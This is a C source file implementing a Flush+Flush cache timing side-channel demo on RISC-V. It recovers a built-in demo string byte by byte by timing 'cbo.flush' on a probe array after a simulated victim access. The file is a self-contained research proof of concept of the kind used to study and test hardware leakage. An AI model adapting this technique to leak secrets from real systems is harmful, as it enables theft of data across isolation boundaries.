#include "riscv_cache_utils.h"

enum {
    ROUNDS_PER_BYTE = 900,
    DEFAULT_ATTEMPTS = 10,
    CANDIDATES_PER_ROUND = 16
};

static uint8_t *probe_array;
static const uint8_t secret[] = "RV Flush+Flush OK";

__attribute__((noinline)) static void victim_access(uint8_t secret_byte) {
    volatile uint8_t *addr = &probe_array[secret_byte * RISCV_PROBE_STRIDE];
    riscv_cache_sink ^= *addr;
}

static struct riscv_byte_recovery recover_byte(uint8_t secret_byte, const struct riscv_flush_calibration *cal) {
    int slow_scores[RISCV_PROBE_VALUES] = {0};
    int fast_scores[RISCV_PROBE_VALUES] = {0};

    for (int round = 0; round < ROUNDS_PER_BYTE; round++) {
        riscv_flush_probe_array(probe_array);
        victim_access(secret_byte);

        uint64_t ticks_by_candidate[RISCV_PROBE_VALUES];
        int selected_slow[RISCV_PROBE_VALUES] = {0};
        int selected_fast[RISCV_PROBE_VALUES] = {0};

        for (int i = 0; i < RISCV_PROBE_VALUES; i++) {
            int candidate = riscv_mix_index(i);
            uint64_t ticks = riscv_time_flush(&probe_array[candidate * RISCV_PROBE_STRIDE]);
            ticks_by_candidate[candidate] = ticks;
        }

        for (int pick = 0; pick < CANDIDATES_PER_ROUND; pick++) {
            uint64_t slowest_ticks = 0;
            uint64_t fastest_ticks = UINT64_MAX;
            int slowest_candidate = 0;
            int fastest_candidate = 0;

            for (int candidate = 0; candidate < RISCV_PROBE_VALUES; candidate++) {
                uint64_t ticks = ticks_by_candidate[candidate];
                if (!selected_slow[candidate] && ticks > slowest_ticks) {
                    slowest_ticks = ticks;
                    slowest_candidate = candidate;
                }
                if (!selected_fast[candidate] && ticks < fastest_ticks) {
                    fastest_ticks = ticks;
                    fastest_candidate = candidate;
                }
            }
            selected_slow[slowest_candidate] = 1;
            selected_fast[fastest_candidate] = 1;
            slow_scores[slowest_candidate]++;
            fast_scores[fastest_candidate]++;
        }
    }

    struct riscv_byte_recovery slow = riscv_rank_byte_scores(slow_scores);
    struct riscv_byte_recovery fast = riscv_rank_byte_scores(fast_scores);
    int slow_margin = slow.best_score - slow.second_score;
    int fast_margin = fast.best_score - fast.second_score;

    if (slow_margin == fast_margin) {
        return cal->cached_is_slow ? slow : fast;
    }
    return slow_margin > fast_margin ? slow : fast;
}

int main(int argc, char **argv) {
    int attempts = riscv_parse_attempts(argc, argv, DEFAULT_ATTEMPTS);
    (void)riscv_pin_to_cpu0();

    if (!riscv_probe_cycle_counter()) {
        fprintf(stderr, "riscv_flush_flush requires user-mode access to the cycle CSR.\n");
        return 2;
    }
    if (!riscv_probe_flush_instruction()) {
        fprintf(stderr, "riscv_flush_flush requires Zicbom 'cbo.flush' usable from user mode; try riscv_prime_probe or riscv_evict_reload.\n");
        return 2;
    }

    probe_array = riscv_alloc_probe_array();
    struct riscv_flush_calibration cal = riscv_calibrate_flush_timing();
    size_t secret_len = sizeof(secret) - 1;
    size_t final_correct = 0;
    char recovered[sizeof(secret)] = {0};
    memset(recovered, '?', secret_len);

    printf("target: \"%s\"\n", (const char *)secret);
    for (size_t i = 0; i < secret_len; i++) {
        int aggregate_scores[RISCV_PROBE_VALUES] = {0};

        for (int attempt = 1; attempt <= attempts; attempt++) {
            struct riscv_byte_recovery result = recover_byte(secret[i], &cal);
            aggregate_scores[result.best]++;
        }

        struct riscv_byte_recovery final = riscv_rank_byte_scores(aggregate_scores);
        recovered[i] = riscv_printable_byte(final.best);
        final_correct += final.best == secret[i];

        printf("recover[%02zu]: target='%c' recovered='%c' current=\"%s\"\n",
               i,
               riscv_printable_byte(secret[i]),
               riscv_printable_byte(final.best),
               recovered);
    }

    double success_rate = riscv_percent(final_correct, secret_len);
    printf("recovered: \"%s\"\n", recovered);

    free(probe_array);
    return success_rate >= 90.0 ? 0 : 1;
}
